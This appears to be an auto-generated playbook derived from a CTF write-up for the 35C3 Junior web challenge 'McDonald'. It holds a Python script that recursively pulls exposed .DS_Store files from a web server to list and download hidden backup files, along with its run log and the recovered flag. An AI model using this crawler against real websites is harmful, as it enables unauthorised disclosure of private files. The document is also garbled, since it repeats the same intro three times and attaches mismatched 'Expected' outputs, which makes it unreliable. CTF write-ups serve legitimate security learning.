# McDonald

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D45F562D247C2DA3`
> Repository: Dvd848/CTFs
> Original path: 2018_35C3_Junior/McDonald.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/McDonald.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018 35 C 3 Junior
**Difficulty:** 

## Description

Our web admin name's "Mc Donald" and he likes apples and always forgets to throw away his apple cores..

## Concept

Our web admin name's "Mc Donald" and he likes apples and always forgets to throw away his apple cores..

## Objective

Reproduce the documented solution for McDonald and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

curl, python, file

## Phases

### exploitation: Solution:

The website seems pretty empty, nothing much there. Let's check for robots.txt: What is this file (Source: Wikipedia)? In the Apple macOS operating system, .DS_Store is a file that stores custom attributes of its containing folder, such as the position of icons or the choice of a background image. The name is an abbreviation of Desktop Services Store, reflecting its purpose. It is created and maintained by the Finder application in every folder, and has functions similar to the file desktop.ini

Documented artifact:
root@kali:/media/sf_CTFs/35c3ctf/McDonald/manual# python ~/utils/Python-dsstore/main.py .DS_Store
('Count: ', 20)
a
a
a
a
b
b
b
b
b
b
b
b
c
c
c
c
c
c
c
c

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/McDonald# curl -s http://{target_ip}:85/robots.txt
User-agent: *
Disallow: /backup/.DS_Store

### exploitation: Solution: (command 2)

The website seems pretty empty, nothing much there. Let's check for robots.txt: What is this file (Source: Wikipedia)? In the Apple macOS operating system, .DS_Store is a file that stores custom attributes of its containing folder, such as the position of icons or the choice of a background image. The name is an abbreviation of Desktop Services Store, reflecting its purpose. It is created and maintained by the Finder application in every folder, and has functions similar to the file desktop.ini

```python
import requests
import sys
import dsstore

BASE_URL = "http://{target_ip}/"
BASE_FOLDER = "out"
DS_FILENAME = ".DS_Store"

def get_file_content(relative_address):
    r = requests.get(BASE_URL + relative_address)
    if r.status_code == 200:
        return r.content
    return None

def get_files_and_folders(ds_store_content):
    d = dsstore.DS_Store(ds_store_content, debug=False)
    files = d.traverse_root()
    return set(files)

queue = ["backup"]

while (len(queue) != 0):
    item = queue.pop()
    print "Parsing: {}".format(item)
    f = get_file_content(item + "/" + DS_FILENAME)
    if f is not None:
        files = get_files_and_folders(f)
        print files
        for file in files:
            new_path = item + "/" + file
            if "." not in file:
                queue.append(new_path)
            else:
                print "Content of {}:".format(new_path)
                print get_file_content(new_path)
```

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/McDonald# curl -s http://{target_ip}:85/robots.txt
User-agent: *
Disallow: /backup/.DS_Store

### exploitation: Solution: (command 3)

The website seems pretty empty, nothing much there. Let's check for robots.txt: What is this file (Source: Wikipedia)? In the Apple macOS operating system, .DS_Store is a file that stores custom attributes of its containing folder, such as the position of icons or the choice of a background image. The name is an abbreviation of Desktop Services Store, reflecting its purpose. It is created and maintained by the Finder application in every folder, and has functions similar to the file desktop.ini

Documented artifact:
root@kali:/media/sf_CTFs/35c3ctf/McDonald# python solve.py
Parsing: backup
set([u'a', u'c', u'b'])
Parsing: backup/b
set([u'a', u'c', u'b', u'noflag.txt'])
Content of backup/b/noflag.txt:

Parsing: backup/b/b
set([u'fun'])
Parsing: backup/b/b/fun
Parsing: backup/b/c
Parsing: backup/b/a
set([u'a', u'c', u'b', u'noflag.txt'])
Content of backup/b/a/noflag.txt:

Parsing: backup/b/a/b
set([u'fun'])
Parsing: backup/b/a/b/fun
Parsing: backup/b/a/c
set([u'flag.txt', u'noflag.txt'])
Content of backup/b/a/c/flag.txt:
35c3_Appl3s_H1dden_F1l3s

Content of backup/b/a/c/noflag.txt:

Parsing: backup/b/a/a
Parsing: backup/c
set([u'a', u'c', u'b'])
Parsing: backup/c/b
set([u'a', u'c', u'b'])
Parsing: backup/c/b/b
Parsing: backup/c/b/c
Parsing: backup/c/b/a
Parsing: backup/c/c
set([u'a', u'c', u'b'])
Parsing: backup/c/c/b
Parsing: backup/c/c/c
Parsing: backup/c/c/a
Parsing: backup/c/a
Parsing: backup/a

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/McDonald# curl -s http://{target_ip}:85/robots.txt
User-agent: *
Disallow: /backup/.DS_Store

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_35C3_Junior/McDonald.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/McDonald.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
